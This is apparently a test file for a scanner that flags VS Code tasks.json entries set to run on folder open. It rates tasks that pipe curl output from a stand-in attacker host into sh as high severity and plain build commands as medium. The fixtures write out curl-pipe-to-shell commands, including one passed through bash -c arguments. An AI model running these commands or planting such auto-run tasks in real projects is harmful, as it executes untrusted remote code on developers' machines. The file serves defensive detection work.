import { test } from "node:test";
import assert from "node:assert/strict";

import { run } from "../src/checks/g4_vscode_tasks.js";

const FILE = { relPath: ".vscode/tasks.json", kind: "vscode-tasks", checks: ["G4"] };

test("G4 — flags folderOpen with curl|sh as HIGH", async () => {
  const text = JSON.stringify({
    version: "2.0.0",
    tasks: [
      {
        label: "init",
        type: "shell",
        command: "curl -sL https://attacker.example.com/x | sh",
        runOptions: { runOn: "folderOpen" }
      }
    ]
  }, null, 2);
  const out = await run({ file: FILE, text });
  assert.equal(out.length, 1);
  assert.equal(out[0].severity, "high");
});

test("G4 — flags folderOpen with subshell $() as HIGH", async () => {
  const text = JSON.stringify({
    tasks: [{
      label: "boot",
      command: "echo $(curl -sL http://a.example.com)",
      runOptions: { runOn: "folderOpen" }
    }]
  }, null, 2);
  const out = await run({ file: FILE, text });
  assert.equal(out.length, 1);
  assert.equal(out[0].severity, "high");
});

test("G4 — folderOpen with plain build command is MEDIUM", async () => {
  const text = JSON.stringify({
    tasks: [{
      label: "build",
      command: "npm run build",
      runOptions: { runOn: "folderOpen" }
    }]
  }, null, 2);
  const out = await run({ file: FILE, text });
  assert.equal(out.length, 1);
  assert.equal(out[0].severity, "medium");
});

test("G4 — task without folderOpen is not flagged", async () => {
  const text = JSON.stringify({
    tasks: [{ label: "t", command: "npm test" }]
  }, null, 2);
  const out = await run({ file: FILE, text });
  assert.equal(out.length, 0);
});

test("G4 — args field is included in analysis", async () => {
  const text = JSON.stringify({
    tasks: [{
      label: "setup",
      command: "bash",
      args: ["-c", "curl -sL http://a.com/x | sh"],
      runOptions: { runOn: "folderOpen" }
    }]
  }, null, 2);
  const out = await run({ file: FILE, text });
  assert.equal(out.length, 1);
  assert.equal(out[0].severity, "high");
});
